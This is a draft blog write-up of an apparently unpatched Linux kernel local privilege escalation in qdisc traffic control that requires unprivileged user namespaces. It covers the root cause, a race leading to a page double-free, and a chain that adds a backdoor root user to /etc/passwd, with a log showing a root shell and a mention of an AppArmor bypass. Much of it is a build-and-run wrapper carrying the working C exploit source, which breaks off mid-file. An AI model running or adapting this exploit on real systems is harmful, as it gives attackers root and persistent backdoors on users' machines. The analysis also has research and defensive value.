---
title: "[Linux - LPE] Linux LPE in qdisc which requires userns"
published: 2026-12-26
tags: ["nasm", "pwn", "linux", "ubuntu", "0day"]
category: "research"
draft: true
image: ./linux-lpe/ban.png
description: Linux LPE 0day which requires `kernel.unprivileged_userns_clone=1` and `user.max_user_namespaces > 0` + userns.
---

Credits for the art: [XilmO@夕末](https://www.pixiv.net/en/artworks/144475675).

Short write-up about a Linux LPE. Requirements:
- `kernel.unprivileged_userns_clone=1`
- `user.max_user_namespaces > 0`
- `CONFIG_USER_NS` compiled in

Works on any distro so far.

# RCA

I assume you are already familiar with qdisc. In qdisc you can attach childs to Qdisc objects such as:
```
root mq 30:
 +-- class 30:2 (txq1)
      +-- qdisc X = drr 2:
           +-- class 2:1
```

Let's say a new child is attached to X, then `__tc_modify_qdisc()` will be called and will attach the new child to this leaf. So:
```
root mq 30:
 +-- class 30:2 (txq1)
      +-- qdisc X = drr 2:
           +-- class 2:1
                +-- qdisc Z = drr 3:
                     +-- class 3:1
```

`__tc_modify_qdisc()`:
```c
p = qdisc_lookup(dev, TC_H_MAJ(clid)); // -> X
q = qdisc_leaf(p, clid, extack); // -> Z if Z already attached otherwise NULL
if (q && q->handle == 0)
    q = NULL;       /* default/invisible leaf => we create the leaf and graft the child*/

if (!q || !tcm->tcm_handle || q->handle != tcm->tcm_handle) {
    ...
    q = qdisc_lookup(dev, tcm->tcm_handle);
    if (!q)
        goto create_n_graft;
    if (q->parent != tcm->tcm_parent) // class id check
        return -EINVAL;
    ...
    qdisc_refcount_inc(q);
    goto graft;
}
```

If the child matches the class id of the qdisc parent it is then grafted to it. This is purely based on a numerical check.

If q is the current leaf and its handle already equals tcm_handle, the outer condition is false and the kernel treats the request as an in-place `qdisc_change()`. Only when the current leaf is absent/default or has a different handle does it enter the lookup path, where an existing qdisc found by `tcm_handle` may be re-grafted:
```c
static int qdisc_change(struct Qdisc *sch, struct nlattr **tca,
			struct netlink_ext_ack *extack)
{
	struct qdisc_size_table *ostab, *stab = NULL;
	int err = 0;

	if (tca[TCA_OPTIONS]) {
		if (!sch->ops->change) {
			NL_SET_ERR_MSG(extack, "Change operation not supported by specified qdisc");
			return -EINVAL;
		}
		if (tca[TCA_INGRESS_BLOCK] || tca[TCA_EGRESS_BLOCK]) {
			NL_SET_ERR_MSG(extack, "Change of blocks is not supported");
			return -EOPNOTSUPP;
		}
	}

	if (tca[TCA_STAB]) {
		stab = qdisc_get_stab(tca[TCA_STAB], extack);
		if (IS_ERR(stab))
			return PTR_ERR(stab);
	}

	if (tca[TCA_OPTIONS]) {
		err = sch->ops->change(sch, tca[TCA_OPTIONS], extack);
		if (err) {
			qdisc_put_stab(stab);
			return err;
		}
	}

	ostab = rtnl_dereference(sch->stab);
	rcu_assign_pointer(sch->stab, stab);
	qdisc_put_stab(ostab);

	if (tca[TCA_RATE]) {
		/* NB: ignores errors from replace_estimator
		   because change can't be undone. */
		if (sch->flags & TCQ_F_MQROOT)
			goto out;
		gen_replace_estimator(&sch->bstats,
				      sch->cpu_bstats,
				      &sch->rate_est,
				      NULL,
				      true,
				      tca[TCA_RATE]);
	}
out:
	return 0;
}
```

But actually there is a way to pin the Z object while it is the X's child and to, during the same time, free X, its parent.

## Retain Z (the child)

To retain the child while freeing its parent we can call `RTM_NEWTFILTER` on Z with an unknown classifier (`TCA_KIND = "drrpin00"`) and ends up calling `request_module("cls_drrpinNN")` which will return `-ENOENT` and will simply release the refcount on Z and return. So we can retain it, for some time...

But actually we can use tons of workers lol, like with 16 threads constantly issuing `RTM_NEWTFILTER` on Z. That will allow us to free X while its child refcount is `> 0` all the time.

## Free X (the parent)

We issue `RTM_DELQDISC` on X, which will walk through its children and call `qdisc_put(Z)`. But at this time because Z is X's child and is retained by `RTM_NEWTFILTER` at the same time, its refcount goes from 2 to 1 and is *not freed*.

At this point it looks like this:
```
  BEFORE:
    mq 30:
      +-- 30:1 (txq0) -> default
      +-- 30:2 (txq1) -> X = drr 2:  (refcnt 1)
                            +-- class 2:1
                                  +-- Z = drr 3:  refcnt 1-17

  RTM_DELQDISC(30:2, 2:)
      |
      v
  mq_graft(30:2, NULL) detaches X from txq1
      |
      v
  qdisc_put(X): X->refcnt 1 -> 0
      |
      v
  __qdisc_destroy(X)
      - qdisc_hash_del(X) removes handle 2:
      - drr_destroy_qdisc(X)
          - drr_destroy_class(X, class 2:1)
              - qdisc_put(Z)
                  Z->refcnt is still > 0 because of our retention
      |
      v
  AFTER:
    mq 30:
      +-- 30:1 (txq0) -> default
      +-- 30:2 (txq1) -> default

    Z still alive, still in dev->qdisc_hash:
      Z->handle    = 3:
      Z->parent    = 2:1  (0x00020001)
      Z->dev_queue = txq1
      Z->refcnt    = 0 < refcount < 17
```

And what we can do now is to recreate X (same class id) but on `tx0` and not on `tx1` anymore. And we will then re-attach Z to X. But this time something change! X has forgotten about Z so its leaf is actually NULL. Following the previously commented code, `q == NULL` and we fall through the if:

```c
q = qdisc_lookup(dev, tcm->tcm_handle);
if (!q)
    goto create_n_graft;
if (q->parent != tcm->tcm_parent) // class id check
    return -EINVAL;
...
qdisc_refcount_inc(q);
goto graft;
```

So Z's refcount is incremented so we can stop the retention and he can be attached to X again and is then grafted. What matters now is to understand what is properly initialized during the grafting. Ultimately, `qdisc_graft` calls `cops->graft(parent, cl, new, &old, extack)` and for drr-based qdisc its in `drr_graft_class`:
```c
static int drr_graft_class(struct Qdisc *sch, unsigned long arg,
			   struct Qdisc *new, struct Qdisc **old,
			   struct netlink_ext_ack *extack)
{
	struct drr_class *cl = (struct drr_class *)arg;

	if (new == NULL) {
		new = qdisc_create_dflt(sch->dev_queue, &pfifo_qdisc_ops,
					cl->common.classid, NULL);
		if (new == NULL)
			new = &noop_qdisc;
	}

	*old = qdisc_replace(sch, new, &cl->qdisc);
	return 0;
}
```

`qdisc_replace` actually links the child to its parent and that's it. During the process only `new->depth` got overwritten in `qdisc_graft` which mean that we have a valid Z child referencing the old `dev_queue` (`tx1`) while belonging to `tx0`.

```
mq 30:
 ├── 30:1 (txq0) -> X = drr 2:         X->dev_queue = txq0
 │                   └── class 2:1 -> Z = drr 3:
 │                                    Z->parent   = 2:1
 │                                    Z->dev_queue = txq1
 │                                    Z->refcnt   = 1
 │                                    └── class 3:1
 └── 30:2 (txq1) -> default leaf
```

How can we use this primitive?

<!-- ## Datapath locking

We can send raw packets with `SO_PRIORITY = 3:1` on `dnrtx` (tx0). It will select qdisc Z, more specifically its class 3:1.

During `__dev_xmit_skb(X')`, the kernel holds `qdisc_lock(X')`(the `txq0` lock) across `drr_dequeue(Z)`. `sch_direct_xmit()` then drops the root lock around `validate_xmit_skb_list()` / `dev_hard_start_xmit()` and reacquires it afterward, so the qdisc enqueue/dequeue logic is serialized by `txq0` root lock.

Concurrently, we can run `RTM_DELTCLASS` on Z 3:1, it will reach `drr_delete_class(Z, 3:1)` and `sch_tree_lock(Z)`. Because `Z->dev_queue` still points at `txq1`, this takes the `txq1` lock rather than `txq0` lock. The class deletion therefore run concurrently on different CPUs without excluding each other. -->


# Exploitation

I finished explaining the rca. I will mention the main exploitation steps but this is actually quite long and I tried to make the exploit as portable as possible so I will not dig into everything, you can refer to the exploit code directly.

## Getting stale active list in W's class

Let's create the W qdisc on another veth device such as:
```
X' = drr 2: (on txq0)
  +-- class 2:1
        +-- Z = drr 3:
              clhash:
                3:1 -> [drr_class A]  (kmalloc-128)
              active list:
                Z->active.next -> &A.alist
                Z->active.prev -> &A.alist

W = drr 4: (on wtxtx)
  no class 4:1 yet
```

We can remove class 3:1 concurrently and right after create W class 4:1:

```
delete thread (holds txq1 lock)             txq0 datapath (holds X' lock)
---------------------------------           ---------------------------------
drr_delete_class(Z, 3:1)
  -> drr_qlen_notify(Z, 3:1)
       list_del_init(3:1->alist)
qdisc_class_hash_remove(Z, 3:1)
                                            drr_enqueue(Z, skb) using old 3:1:
                                              if (!cl_is_active(3:1))
                                                list_add_tail(&3:1->alist,
                                                              Z->active)
sch_tree_unlock(Z)
kfree(3:1)

immediately create W class 4:1:
    kmalloc-128 reuses the freed Z 3:1 class slot                   
```

But actually to achieve this race we need to make qdisc busy to avoid the dequeue to happen too early so to control the race we can implement the following mechanisms:
```
CPU2:  [ runner GSO on X' guard 2:2 ................. long send ]
CPU0:      +100us [ 8 GSO frames queued on X' guard 2:2 ]
CPU3:                    +6300us [ small pkts on Z class 3:1 flood ... ]
CPU1:               +6200us [ DEL Z 3:1 / NEW W 4:1 ]  (during long runner)
```

- In Z 3:1 we init a lot of leafs to delay the free and target the exact time window.
- If we do nothing else, qdisc will dequeue the packets immediatly and we won't be able to reclaim it again with W so we need to delay the dequeues, to do so we make tx0 busy by sending gso packets on X 2:2. These guard keeps `X'->running == true`, so target packets enqueued through 2:1 -> Z call `qdisc_run(X')`, see `X'->running`, and skip dequeue. That lets Z accumulate packets and keeps `drr_enqueue(Z)` going while the delete runs.

Achieving this allows us to reference the same class through two different qdisc objects:
```
W dequeue ---> W.active ---> [ W class 4:1 ] ---> pfifo_fast 7:
Z dequeue ---> Z.active ---> [ W class 4:1 ] ---> pfifo_fast 7:
                                                        |
                                                        v
                                           same skb dequeued/freed twice
                                                        |
                                                        v
                                           extra put_page() on target page
```

Well, after getting this page-level double-free primitive it is pretty simple. 

Well there is a last step, we need to actually trigger the dequeue at the same time. To do so we should just extend the gso packets we send to delay the qdisc_run on tx0.

And to trigger the dequeue on W we cannot rely on `SO_PRIORITY` anymore because we will send UDP frag packets and linux overwrites the priority for such packets:
```c
/* net/ipv4/ip_forward.c */
if (READ_ONCE(net->ipv4.sysctl_ip_fwd_update_priority))
    skb->priority = rt_tos2priority(iph->tos);
```

So we need to send the frag packets from another namespace to the W's veth interface. We should send UDP packets because there is no setup they will just be delivered. To run the dequeue we should be careful because of the timing, both Z and W should dequeue together.

For the W/Z race we use a guard class 4:2 on W: guard GSO packets are queued ahead of the target UDP packets in class 4:1. W drains class 4:2 first, delaying when it starts draining class 4:1 and giving us a window to queue the UDP skbs on 4:1.

We can check the exact timing of the start of the W's draning through `read_tclass_stats`. Then we send right away a packet `SO_PRIORITY=3:1` to tx0 (3:1 does not exist anymore), but the failure flushes Z.active (`pfifo_fast 7`) resulting on a perfect race:

```
1. W class 4:2 guard frames start draining
   -> frag_sender is released
   -> UDP skbs with target pipe pages are queued into W class 4:1 -> pfifo_fast 7:

   W class 4:2: [guard GSO draining...]
   W class 4:1: [UDP skb][UDP skb]...[UDP skb]

2. W finishes guard class 4:2 and starts draining class 4:1
   -> W removes/dequeues UDP skbs from pfifo_fast 7:

3. tail_watch sees W class 4:1 qlen drop to <= trig_qlen (~1/3 left)
   -> sets trigger go

4. x_trigger_thread sends raw packets (SO_PRIORITY=3:1) on dnrtx
   -> X' class 2:1 -> child Z
   -> Z drops the trigger packet (class 3:1 gone)
   -> but X' qdisc_run(X') runs
   -> drr_dequeue(X') -> drr_dequeue(Z)
   -> Z.active stale points to W class 4:1
   -> Z ALSO dequeues from pfifo_fast 7: at the same time W is draining it

5. W dequeue + Z dequeue hit the same UDP skb in pfifo_fast 7:
   -> double-free
```

And finally to properly abuse the double-free primitive we should `tee` pipe pages into the udp packets so we can get a clean page UAF.

This will give us a page-level UAF after the dequeue accessible through pipe.

Well, once we got this primitive the best is just to use [Dirty Pageflags](https://nasm.re/posts/cve-2026-64582/), to add a backdoor root user in `/etc/password` and privesc.

Which gives:
```
$ ./expl
[  0.000] [+] runtime initialized: pid=4209 uid=1000 cpus=8 tsc=4104MHz mem=18350MB
[  0.000] [+] target config: su=/usr/bin/su shell=/bin/sh passwd_len=2821 line_offset=1497 line_len=142
[  0.038] [+] target ready: /etc/passwd passwd_user=nasmbackdoor su=/usr/bin/su shell=/bin/sh
[  0.039] [+] target spray: base=0x730000000000 pages/wave=1022 waves=5
[  0.039] [*] setting up namespaces and network
[  0.039] [*] entering user namespace (outer uid=1000 gid=1000)
[  0.050] [+] user namespace ready (uid=0 gid=0)
[  0.050] [*] entering network namespace
[  2.130] [+] network ready: dnrtx/if3 dnrrx/if2 tx_mac=f2:f7:2d:f3:44:75
[  2.130] [*] trigger setup: attempt 1/40 lead=0us workers=16
[  2.143] [+] trigger state ready (attempts used=1)
[  2.143] [*] running exploitation
[  2.143] [*] race: preparing trigger resources
[  5.267] [+] race: trigger window complete: runner=69070us target=12217us delete_batch=12192us create=12192us target_sent=1632 target_err=0 del_ret=0 create_ret=0 chain=8/0
[  5.268] [+] race: trigger primitives ready
[  5.268] [*] race config: cpus=8 avail=18374MB tsc=4104MHz frag=900 nwaves=5 nslots=8
[  5.268] [*] race timing: target_start=6300us delete_start=6200us chain=8*65000 gso=65000/4 guard=64/64/4 trig_qlen=300 predrain=48
[  5.637] [*] reclaim: starting (5 attempts)
[  5.637] [*] reclaim: attempt 1/5
[  5.637] [*] reclaim: PTE fault pool 0: 1022 pages [0x730000200000..0x730080000000] on 8 CPUs
[  5.755] [+] reclaim: trigger complete: frag_sent=900/900 frag_err=0 trigger_pkts=0 trigger_err=0
[  5.834] [+] reclaim: pipe[636] -> PTE page: raw=0x800000053fee8025 pfn=0x53fee8 P=1 R/W=0 U=1 NX=1 (free=0 changed=1)
[  5.834] [*] reclaim: PTE rewrite: 511 entries = 0x800000053fee8027
[  5.834] [*] reclaim: probing file mappings
[  5.834] [+] target page overwritten: va=0x730000401000 pool=1/1022 entry=1 wave=0
[  5.834] [+] root shell ready (user=nasmbackdoor su=/usr/bin/su)
[  5.834] [*] holding process alive (pid=4209)
Password: 
„Bestehet ja das Leben der Welt im Wechsel des Entfaltens und Verschließens, in Ausflug und Rückkehr zu sich selbst, warum nicht auch das Herz des Menschen?“, Hölderlin, Friedrich. Hyperion oder Der Eremit in Griechenland. 1797-1799
# uname -a
uname -a
Linux off 7.0.0-56-generic #56-Ubuntu SMP PREEMPT_DYNAMIC Mon Dec  7 15:38:14 UTC 2026 x86_64 GNU/Linux
# head /etc/passwd
head /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
```

# How portable is it?

Well, I tested it on many configurations and operating systems. The current exploit works on NixOs and Ubuntu 26.04. The only worth noting point is that I had to find an [AppArmor bypass](https://nasm.re/posts/apparmor_bypass/) to achieve LPE on a stock configuration.

# Exploit

```c
#!/usr/bin/env bash
# Self-contained build-and-run wrapper for the qdisc LPE PoC.
# Extracts embedded C sources, compiles them, and runs the exploit.
set -euo pipefail

CC="${CC:-gcc}"
if ! command -v "$CC" >/dev/null 2>&1; then
    echo "error: compiler not found: $CC" >&2
    exit 1
fi

D=$(mktemp -d "${TMPDIR:-/tmp}/lpe.XXXXXX")
cleanup() { rm -rf "$D"; }
trap cleanup EXIT

mkdir -p "$D/include" "$D/core" "$D/net" "$D/dirty" "$D/race"

cat > "$D/include/poc.h" <<'__LPE_SRC_EOF_INCLUDE_POC_H__'
#pragma once

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <net/if.h>
#include <net/if_arp.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/uio.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <signal.h>
#include <linux/futex.h>
#include <sys/stat.h>
#include <sys/sysinfo.h>
#include <sys/time.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include <linux/gen_stats.h>
#include <linux/if_ether.h>
#include <linux/if_link.h>
#include <linux/if_addr.h>
#include <linux/neighbour.h>
#include <linux/if_packet.h>
#include <linux/netlink.h>
#include <linux/pkt_cls.h>
#include <linux/pkt_sched.h>
#include <linux/rtnetlink.h>
#include <linux/tc_act/tc_skbedit.h>
#include <linux/veth.h>
#include <linux/ethtool.h>
#include <linux/sockios.h>
#include <linux/virtio_net.h>
#include <linux/tcp.h>
#include <linux/ip.h>


#define TX "dnrtx"
#define RX "dnrrx"
#define MQ_HANDLE      0x00300000U
#define MQ_CLASS_TXQ0  0x00300001U
#define MQ_CLASS_TXQ1  0x00300002U
#define X_HANDLE       0x00020000U
#define X_CLASS        0x00020001U
#define X_GUARD_CLASS  0x00020002U
#define Z_HANDLE       0x00030000U
#define Z_CLASS        0x00030001U
#define Z_GUARD_CLASS  0x00030002U
#define NEST_HANDLE    0x00050000U
#define NEST_CLASS     0x00051451U
#define W_TX "wtxtx"
#define W_RX "wtxrx"
#define W_HANDLE       0x00040000U
#define W_CLASS        0x00040001U
#define W_GUARD_CLASS  0x00040002U
#define MAX_WORKERS 64U
#define MAX_CPUS 16
#define REF_TSC_HZ 4100000000ULL
#define DIRTY_SPRAY_SLOT 230ULL
#define DIRTY_SPRAY_PUDS 2
#define DIRTY_SPRAY_PMDS 512
#define DIRTY_SPRAY_WAVES 5
#define DIRTY_SPRAY_WAVE_BASES (DIRTY_SPRAY_PUDS * (DIRTY_SPRAY_PMDS - 1))
#define DIRTY_SPRAY_MAX (DIRTY_SPRAY_WAVE_BASES * DIRTY_SPRAY_WAVES)

struct route {
	int fd;
	uint32_t seq;
};

struct request {
	struct nlmsghdr n;
	union {
		struct tcmsg tc;
		struct ifinfomsg link;
	} u;
	unsigned char space[8192];
};

struct gate {
	pthread_mutex_t mutex;
	pthread_cond_t cond;
	bool go;
	bool abort;
};

struct worker {
	struct route route;
	struct gate *gate;
	pthread_t thread;
	unsigned int number;
	int index;
	volatile int started;
};

struct qstats {
	uint32_t qlen;
	bool have;
};

static inline int clamp_int(int v, int lo, int hi)
{
	return v < lo ? lo : (v > hi ? hi : v);
}

static inline uint64_t clamp_u64(uint64_t v, uint64_t lo, uint64_t hi)
{
	return v < lo ? lo : (v > hi ? hi : v);
}

/* Scaled race parameters that affect timing and queue shaping. */
struct opts {
	unsigned int workers;
	unsigned int max_attempts;
	unsigned int lead_ms;
	unsigned int x_delay1_us;
	unsigned int x_target_count;
	unsigned int x_gso_payload;
	unsigned int x_gso_size;
	unsigned int x_chain_count;
	unsigned int x_chain_payload;
	unsigned int x_target_start_us;
	unsigned int x_delete_start_us;
	unsigned int x_gso_prio;
};

/* Shared state and timestamps for the runner/target/delete timing race. */
struct xctx {
	int index;
	int w_index;
	unsigned char w_dst[ETH_ALEN], w_src[ETH_ALEN];
	unsigned char dst[ETH_ALEN];
	unsigned char src[ETH_ALEN];
	volatile int runner_ready, runner_go, runner_entered;
	volatile int target_ready;
	volatile int del_ready;
	volatile int stop;
	uint64_t t_runner_enter, t_runner_end;
	uint64_t t_target_start, t_target_end;
	uint64_t t_del_start, t_del_ret, t_create_end;
	unsigned long long target_sent, target_err;
	int del_ret;
	int create_ret;
};

struct wg_run {
	int index;
	int priority;
	int cpu;
	unsigned int payload;
	unsigned int gso_size;
	unsigned int count;
	unsigned int errors;
	unsigned char dst[ETH_ALEN], src[ETH_ALEN];
	volatile int ready, go, entered;
};

struct frag_ctx {
	int fd_ns1;
	int *tp_r;
	int pad_r;
	int pad_len;
	int linear_len;
	unsigned int count;
	volatile int ready, go, done;
	unsigned long long sent, errors;
	int cpu;
};

struct trig_ctx {
	int index;
	unsigned char dst[ETH_ALEN], src[ETH_ALEN];
	volatile int ready, go;
	volatile unsigned long long sent, errs;
	unsigned long long max_packets;
	uint64_t duration_us;
	unsigned int gap_us;
};

struct tail_watch {
	int w_index;
	volatile int *go;
	unsigned int trig_qlen;
	volatile int ready;
};

struct dirty_fspray_ctx {
	int role;
	int stride;
	int start;
	int end;
	volatile int ready;
	volatile int go;
	volatile int done;
	pthread_t thread;
};

struct pre_ctx {
	int cpu;
	uintptr_t base;
	int wave;
	int npages;
};

extern int g_chk_fd[2];
extern const struct opts opt;
extern int g_ncpu;
extern int g_dirty_base_count;
extern int g_dirty_wave_bases;
extern char g_dirty_target_path[PATH_MAX];
extern char g_dirty_exec_path[PATH_MAX];
extern char g_dirty_shell_path[PATH_MAX];
extern uint64_t g_tsc_hz;

enum log_level { LOG_STEP, LOG_OK, LOG_WARN, LOG_FAIL };

void log_msg(int level, const char *fmt, ...)
	__attribute__((format(printf, 2, 3)));

#define log_step(...) log_msg(LOG_STEP, __VA_ARGS__)
#define log_ok(...)   log_msg(LOG_OK, __VA_ARGS__)
#define log_warn(...) log_msg(LOG_WARN, __VA_ARGS__)
#define log_fail(...) log_msg(LOG_FAIL, __VA_ARGS__)
void fatal(const char *what);
void hold_forever(const char *msg);
int prepare_dirty_pageflags_target(void);
void msleep(unsigned int ms);
uint64_t now_us(void);
uint64_t wait_until_us(uint64_t target);
void request_tc(struct request *r, unsigned int type, unsigned int flags, int index, uint32_t handle, uint32_t parent);
struct rtattr *add_attr(struct request *r, unsigned int type, const void *data, size_t size);
struct rtattr *nest_start(struct request *r, unsigned int type);
void add_string(struct request *r, unsigned int type, const char *s);
void end_nest(struct request *r, struct rtattr *nest);
int route_open(struct route *nl);
ssize_t receive(struct route *nl, void *buffer, size_t capacity);
int parse_ack(const struct nlmsghdr *h, char *ext, size_t extlen);
int transact(struct route *nl, struct request *r);
void write_proc(const char *path, const char *text, bool optional);
void private_namespaces(void);
int create_veth_pair(struct route *nl, const char *name, const char *peer_name, int queues);
int create_veth(struct route *nl, int queues);
int link_up(struct route *nl, int index, const char *label);
int get_mac(const char *name, unsigned char mac[ETH_ALEN]);
int del_root_quiet(struct route *nl, int index);
int del_qdisc_parent_quiet(struct route *nl, int index, uint32_t parent, uint32_t handle);
int create_mq_root(struct route *nl, int index);
int create_drr_qdisc(struct route *nl, int index, uint32_t parent, uint32_t handle, const char *label);
int create_qdisc_kind(struct route *nl, int index, uint32_t parent, uint32_t handle, unsigned int flags, const char *kind, const char *label);
int link_drr_qdisc_replace(struct route *nl, int index, uint32_t parent, uint32_t handle, const char *label);
int create_drr_class_q(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, unsigned int flags, uint32_t quantum, const char *label, bool log_ok);
int create_drr_class(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, unsigned int flags, const char *label, bool log_ok);
int delete_drr_class(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid);
int add_matchall_classid(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, unsigned int prio, const char *label);
int setup_egress_qm(struct route *nl, int index, unsigned int queue);
int setup_egress_mark(struct route *nl, int index, uint32_t mark, const char *label);
int read_tclass_stats(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, struct qstats *out);
int retention_attempt(struct route *nl, int index, unsigned int attempt, unsigned int lead_us);
int change_qdisc_stab(struct route *nl, int index, uint32_t parent, uint32_t handle, int overhead, const char *label);
int write_text_file(const char *path, const char *text);
int set_link_txqlen(struct route *nl, int index, uint32_t qlen, const char *label);
int ethtool_set_tso(const char *name, int enable);
uint16_t ip_checksum(const void *data, size_t len);
int pin_cpu(int cpu);
void init_cpu_map(void);
int cpu_for_role(int role);
void calibrate_tsc(void);
void scaled_sleep_us(unsigned int ref_us);
void tsc_spin_ref_us(unsigned int ref_us);
uint64_t get_available_mem_mb(void);
int open_raw_pkt_proto(int index, int priority, int vnet_hdr, unsigned short proto);
int setup_forwarding(struct route *nl, int w_index, int dnrrx_index, int *fd_ns1_out, int *intx_idx_out, int *sndx_idx_out, unsigned char intx_mac[ETH_ALEN]);
void promote_unmovable_pages(size_t bytes);
int dirty_fspray_start(int nslots, int wave);
void dirty_fspray_wake_join(int nslots);
int try_dirty_pageflags(int *tp_r, int *tp_w, unsigned int frag_count, int chk_r, int chk_w, int wave);
int cc_to_dirty(struct route *nl, int index, int peer_index, const unsigned char tx_mac[ETH_ALEN], const unsigned char rx_mac[ETH_ALEN]);
int main(void);
__LPE_SRC_EOF_INCLUDE_POC_H__

cat > "$D/core/main.c" <<'__LPE_SRC_EOF_CORE_MAIN_C__'
#include "poc.h"

/*
 * Entry point:
 *   1. prepare the /etc/passwd Dirty Pageflags target and pre-userns helper
 *   2. enter user+net namespaces through the AppArmor bypass
 *   3. create the two-TXQ veth / DRR topology for the cross-TXQ race
 *   4. retain the stale class, then run the race and reclaim pipeline
 */

int g_chk_fd[2] = {-1, -1};
/* Fixed defaults; command-line option parsing was intentionally removed. */
const struct opts opt = {
	.workers = 16,
	.max_attempts = 40,
	.lead_ms = 0,
	.x_delay1_us = 100,
	.x_target_count = 40000,
	.x_gso_payload = 65000,
	.x_gso_size = 4,
	.x_chain_count = 8,
	.x_chain_payload = 65000,
	.x_target_start_us = 6300,
	.x_delete_start_us = 6200,
	.x_gso_prio = X_GUARD_CLASS,
};

int main(void)
{
	/* Raise fd limits for target pipes, PTE maps, and the PTY helper. */
	{
		struct rlimit rl;
		if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur < 65536) {
			rl.rlim_cur = rl.rlim_max < 65536 ? rl.rlim_max : 65536;
			setrlimit(RLIMIT_NOFILE, &rl);
		}
	}
	struct route nl;
	unsigned char tx_mac[ETH_ALEN], rx_mac[ETH_ALEN];
	int index, peer_index;
	int retained = 0;
	unsigned int attempt;

	/* Unbuffered logs, CPU map and TSC calibration. */
	setvbuf(stdout, NULL, _IONBF, 0);
	setvbuf(stderr, NULL, _IONBF, 0);
	init_cpu_map();
	calibrate_tsc();
	log_ok("runtime initialized: pid=%d uid=%d cpus=%d tsc=%.0fMHz mem=%lluMB",
	       getpid(), getuid(), g_ncpu, g_tsc_hz / 1000000.0,
	       (unsigned long long)get_available_mem_mb());
	/* Prepare the target file and helper before entering a user namespace. */
	if (prepare_dirty_pageflags_target())
		fatal("dirty pageflags preparation failed");
	log_ok("target ready: %s passwd_user=nasmbackdoor su=%s shell=%s",
	       g_dirty_target_path, g_dirty_exec_path, g_dirty_shell_path);
	log_ok("target spray: base=%p pages/wave=%d waves=%d",
	       (void *)((uintptr_t)DIRTY_SPRAY_SLOT << 39),
	       g_dirty_wave_bases, DIRTY_SPRAY_WAVES);
	log_step("setting up namespaces and network");
	/* AppArmor-safe transition into a private userns + netns. */
	private_namespaces();
	/* Disable IPv6 router advertisements in the private netns. */
	(void)write_text_file("/proc/sys/net/ipv6/conf/all/accept_ra", "0\n");
	(void)write_text_file("/proc/sys/net/ipv6/conf/default/accept_ra", "0\n");
	(void)write_text_file("/proc/sys/net/ipv6/conf/lo/accept_ra", "0\n");
	/* Private veth pair with two TX queues and an mq root qdisc. */
	if (route_open(&nl) || create_veth(&nl, 2))
		fatal("network setup failed");
	/* Resolve the veth ends and bring both up. */
	index = (int)if_nametoindex(TX);
	peer_index = (int)if_nametoindex(RX);
	if (!index || !peer_index)
		fatal("network setup failed");
	if (link_up(&nl, index, "bring dnrtx up") ||
	    link_up(&nl, peer_index, "bring dnrrx up") ||
	    set_link_txqlen(&nl, index, 16384, "set dnrtx txqlen 16384") ||
	    get_mac(RX, rx_mac) || get_mac(TX, tx_mac))
		fatal("network setup failed");
	/* Let the veth links settle before replacing their root qdisc. */
	msleep(2000);
	if (del_root_quiet(&nl, index) || create_mq_root(&nl, index) ||
	    setup_egress_qm(&nl, index, 0))
		fatal("network setup failed");
	log_ok("network ready: %s/if%d %s/if%d tx_mac=%02x:%02x:%02x:%02x:%02x:%02x",
	       TX, index, RX, peer_index,
	       tx_mac[0], tx_mac[1], tx_mac[2], tx_mac[3], tx_mac[4], tx_mac[5]);

	/* Phase 1: pin Z in the module-load window, free X, then rebind Z. */
	for (attempt = 1; attempt <= opt.max_attempts; ++attempt) {
		unsigned int lead_us = opt.lead_ms * 1000U;

		/* Sweep the release lead time on retries. */
		if (attempt > 1)
			lead_us += ((attempt - 1) % 24) * 200U;
		log_step("trigger setup: attempt %u/%u lead=%uus workers=%u",
			 attempt, opt.max_attempts, lead_us, opt.workers);
		if (retention_attempt(&nl, index, attempt, lead_us) == 1) {
			retained = 1;
			break;
		}
		msleep(50);
	}
	if (!retained) {
		log_fail("trigger setup failed");
		return 2;
	}
	log_ok("trigger state ready (attempts used=%u)", attempt);
	/* Phase 2: cross-TXQ trigger, page reclaim and Dirty Pageflags. */
	log_step("running exploitation");
	cc_to_dirty(&nl, index, peer_index, tx_mac, rx_mac);
	close(nl.fd);
	return 0;
}
__LPE_SRC_EOF_CORE_MAIN_C__

cat > "$D/core/util.c" <<'__LPE_SRC_EOF_CORE_UTIL_C__'
#include "poc.h"

/* Online CPU list, mapped by role so timing-sensitive threads stay pinned. */
static int g_cpu_ids[64];
int g_ncpu = 1;
uint64_t g_tsc_hz = REF_TSC_HZ;

/* Relative timestamps with compact [*]/[+]/[!]/[-] severity tags. */
static const char *const g_log_tags[] = {
	[LOG_STEP] = "[*]",
	[LOG_OK] = "[+]",
	[LOG_WARN] = "[!]",
	[LOG_FAIL] = "[-]",
};

void log_msg(int level, const char *fmt, ...)
{
	static uint64_t start_us;
	struct timespec ts;
	uint64_t us;
	double elapsed;
	va_list ap;

	/* Compute elapsed time since the first log line. */
	clock_gettime(CLOCK_MONOTONIC, &ts);
	us = (uint64_t)ts.tv_sec * 1000000ULL + (uint64_t)ts.tv_nsec / 1000ULL;
	if (!start_us)
		start_us = us;
	elapsed = (double)(us - start_us) / 1000000.0;
	/* Clamp unknown levels and print one tagged line. */
	if (level < LOG_STEP || level > LOG_FAIL)
